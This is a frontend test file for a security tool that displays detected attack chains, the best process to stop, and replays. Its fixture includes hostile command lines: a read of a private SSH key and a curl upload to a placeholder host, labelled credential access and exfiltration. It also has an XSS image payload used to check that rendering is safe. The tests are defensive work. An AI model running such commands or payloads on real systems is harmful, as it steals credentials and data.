import { describe, it, expect, beforeEach, vi } from "vitest";
import { render, screen, waitFor, within } from "@testing-library/react";
import userEvent from "@testing-library/user-event";
import { QueryClient, QueryClientProvider } from "@tanstack/react-query";
import { MemoryRouter, Route, Routes } from "react-router-dom";
import { ChainDetail } from "./ChainDetail";
import { Chains } from "./Chains";
import type { ChainDetail as Chain, ChainNode } from "../services/chains";
import { describeCut, formatOffset, toRows } from "../components/chains/model";

const mockList = vi.fn();
const mockGet = vi.fn();
vi.mock("../services/chains", () => ({
  chainsApi: {
    list: () => mockList(),
    get: (id: string) => mockGet(id),
  },
}));

const at = (s: number) => `2026-12-24T10:00:0${s}.000000+00:00`;

function proc(
  id: string,
  parent: string | null,
  argv: string,
  t: number,
  signal?: { name: string; tactic: string; alert?: boolean },
): ChainNode {
  return {
    id,
    pid: 100 + t,
    uid: 33,
    name: argv.split(" ")[0],
    ghost: false,
    start: at(t),
    parent,
    inferred: false,
    commands: [{ ts: at(t), exe: argv, argv: argv.split(" ") }],
    signals: signal
      ? [
          {
            ts: at(t),
            event_id: `e${t}`,
            technique: `T${t}`,
            weight: signal.alert ? 0.9 : 0.4,
            alert: false,
            reason: signal.name,
            ...signal,
          },
        ]
      : [],
  };
}

const CHAIN: Chain = {
  chain_id: "c1",
  hostname: "web-01",
  status: "open",
  merged_into: null,
  origin: "emergent",
  severity: "critical",
  score: 0.93,
  title: "Discovery → Credential access → Exfiltration",
  tactics: ["discovery", "credential-access", "exfiltration"],
  techniques: ["T1", "T2", "T3"],
  step_count: 3,
  first_seen: at(1),
  last_seen: at(3),
  detected_at: at(2),
  first_alert_at: null,
  alerts: [],
  graph: {
    nodes: [
      proc("p0", null, "bash", 0),
      proc("p1", "p0", "whoami", 1, {
        name: "Account discovery",
        tactic: "discovery",
      }),
      proc("p2", "p0", "cat /home/dev/.ssh/id_rsa", 2, {
        name: "Credential file read",
        tactic: "credential-access",
      }),
      proc("p3", "p0", "curl -T b.tgz https://x", 3, {
        name: "File upload",
        tactic: "exfiltration",
      }),
    ],
    artifacts: [],
    cuts: {
      p0: {
        blocks: ["p3"],
        prevented: 1,
        remaining: 0,
        share: 1,
        collateral: 0,
        inferred: false,
      },
      p1: {
        blocks: [],
        prevented: 0,
        remaining: 1,
        share: 0,
        collateral: 0,
        inferred: false,
      },
    },
    best_cut: "p0",
    truncated: false,
  },
};

function renderAt(path: string) {
  const client = new QueryClient({
    defaultOptions: { queries: { retry: false, gcTime: 0 } },
  });
  return render(
    <QueryClientProvider client={client}>
      <MemoryRouter initialEntries={[path]}>
        <Routes>
          <Route path="/chains" element={<Chains />} />
          <Route path="/chains/:id" element={<ChainDetail />} />
        </Routes>
      </MemoryRouter>
    </QueryClientProvider>,
  );
}

beforeEach(() => {
  vi.clearAllMocks();
  mockGet.mockResolvedValue({ data: CHAIN });
  mockList.mockResolvedValue({ data: { chains: [CHAIN] } });
});

describe("Chains", () => {
  it("lists a chain that no single command alerted on", async () => {
    renderAt("/chains");
    expect(await screen.findByText(CHAIN.title)).toBeInTheDocument();
    expect(screen.getByText("No single command alerted.")).toBeInTheDocument();
  });

  it("tells an outage apart from an empty list", async () => {
    mockList.mockRejectedValue(new Error("503"));
    renderAt("/chains");
    expect(await screen.findByRole("alert")).toHaveTextContent(
      /could not be loaded/,
    );
    expect(screen.queryByText("No attack chains")).not.toBeInTheDocument();
  });
});

describe("ChainDetail", () => {
  it("opens on the suggested stop and marks what it prevents", async () => {
    renderAt("/chains/c1");
    const panel = await screen.findByLabelText("Selected process");
    expect(panel).toHaveTextContent("would have prevented 1 of 1 later step");
    const rows = within(screen.getByLabelText("Processes")).getAllByRole(
      "button",
    );
    expect(rows[0]).toHaveTextContent("Best place to stop");
    expect(rows[3]).toHaveTextContent("Prevented");
    expect(rows[1]).not.toHaveTextContent("Prevented");
  });

  it("re-evaluates when another process is selected", async () => {
    renderAt("/chains/c1");
    const list = await screen.findByLabelText("Processes");
    await userEvent.click(within(list).getByText("whoami"));
    expect(screen.getByLabelText("Selected process")).toHaveTextContent(
      "would not have prevented any of the 1 later step",
    );
    expect(within(list).queryByText("Prevented")).not.toBeInTheDocument();
  });

  it("says a process born after detection could not have been stopped", async () => {
    renderAt("/chains/c1");
    const list = await screen.findByLabelText("Processes");
    await userEvent.click(within(list).getByText(/curl -T/));
    expect(screen.getByLabelText("Selected process")).toHaveTextContent(
      "did not exist yet",
    );
  });

  it("replays from the first step", async () => {
    renderAt("/chains/c1");
    await userEvent.click(
      await screen.findByRole("button", { name: "Replay" }),
    );
    expect(screen.getByText("Step 0 of 3")).toBeInTheDocument();
    await waitFor(
      () => expect(screen.getByText("Step 1 of 3")).toBeInTheDocument(),
      {
        timeout: 2000,
      },
    );
  });

  it("renders attacker-controlled arguments as text", async () => {
    const hostile = structuredClone(CHAIN);
    hostile.graph.nodes[1].commands[0].argv = ["<img src=x onerror=alert(1)>"];
    mockGet.mockResolvedValue({ data: hostile });
    renderAt("/chains/c1");
    expect(
      await screen.findByText("<img src=x onerror=alert(1)>"),
    ).toBeInTheDocument();
    expect(document.querySelector("img")).toBeNull();
  });
});

describe("chain model", () => {
  it("measures depth and which side of detection a process is on", () => {
    const rows = toRows(CHAIN);
    expect(rows.map((r) => r.depth)).toEqual([0, 1, 1, 1]);
    expect(rows.map((r) => r.afterDetection)).toEqual([
      false,
      false,
      false,
      true,
    ]);
  });

  it("states the cost of a stop", () => {
    const text = describeCut(
      CHAIN.graph.nodes[0],
      { ...CHAIN.graph.cuts.p0, collateral: 3 },
      CHAIN.detected_at,
    );
    expect(text).toContain("blocked 3 other commands");
  });

  it("formats offsets by scale", () => {
    expect(formatOffset(at(1), at(2))).toBe("+1.0s");
    expect(formatOffset("2026-01-01T00:00:00Z", "2026-01-01T02:05:00Z")).toBe(
      "+2h 5m",
    );
  });
});
